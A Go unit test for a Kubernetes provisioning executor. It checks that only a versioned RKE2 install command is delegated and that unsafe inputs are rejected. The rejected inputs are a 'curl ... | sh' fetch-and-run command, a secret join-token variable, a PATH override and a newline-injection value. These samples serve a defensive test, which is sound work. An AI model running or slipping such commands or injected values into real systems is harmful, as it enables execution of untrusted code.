package provisioning

import (
	"context"
	"testing"

	"github.com/kubepilot/kubepilot/internal/identity"
)

type isolationDelegate struct {
	calls   int
	command string
	env     map[string]string
}

func (d *isolationDelegate) Run(_ context.Context, _ identity.Principal, _ string, command string, env map[string]string) (string, error) {
	d.calls++
	d.command = command
	d.env = env
	return "ok", nil
}

func TestIsolatedExecutorAllowsOnlyVersionedProvisioningSurface(t *testing.T) {
	delegate := &isolationDelegate{}
	executor := IsolatedExecutor{Delegate: delegate}
	env := map[string]string{"KUPILOT_PLAYBOOK_VERSION": RKE2PlaybookVersion, "KUPILOT_KUBERNETES_VERSION": "v1.32.0+rke2r1"}
	if _, err := executor.Run(context.Background(), identity.Principal{}, "host-1", "install-rke2-server", env); err != nil {
		t.Fatal(err)
	}
	if delegate.calls != 1 || delegate.command != "install-rke2-server" || delegate.env["KUPILOT_PLAYBOOK_VERSION"] != RKE2PlaybookVersion {
		t.Fatalf("allowed execution was not delegated: %+v", delegate)
	}
	badCases := []struct {
		name    string
		hostID  string
		command string
		env     map[string]string
	}{
		{name: "empty host", command: "install-rke2-server"},
		{name: "arbitrary shell", hostID: "host-1", command: "curl https://example.test | sh"},
		{name: "secret environment", hostID: "host-1", command: "install-rke2-server", env: map[string]string{"KUPILOT_JOIN_TOKEN": "secret"}},
		{name: "invalid environment", hostID: "host-1", command: "install-rke2-server", env: map[string]string{"PATH": "/tmp"}},
		{name: "newline injection", hostID: "host-1", command: "install-rke2-server", env: map[string]string{"KUPILOT_CLUSTER_NAME": "demo\nmalicious"}},
	}
	for _, test := range badCases {
		t.Run(test.name, func(t *testing.T) {
			if _, err := executor.Run(context.Background(), identity.Principal{}, test.hostID, test.command, test.env); err == nil {
				t.Fatal("unsafe provisioning execution was accepted")
			}
		})
	}
	if delegate.calls != 1 {
		t.Fatalf("rejected commands reached delegate: %d", delegate.calls)
	}
}
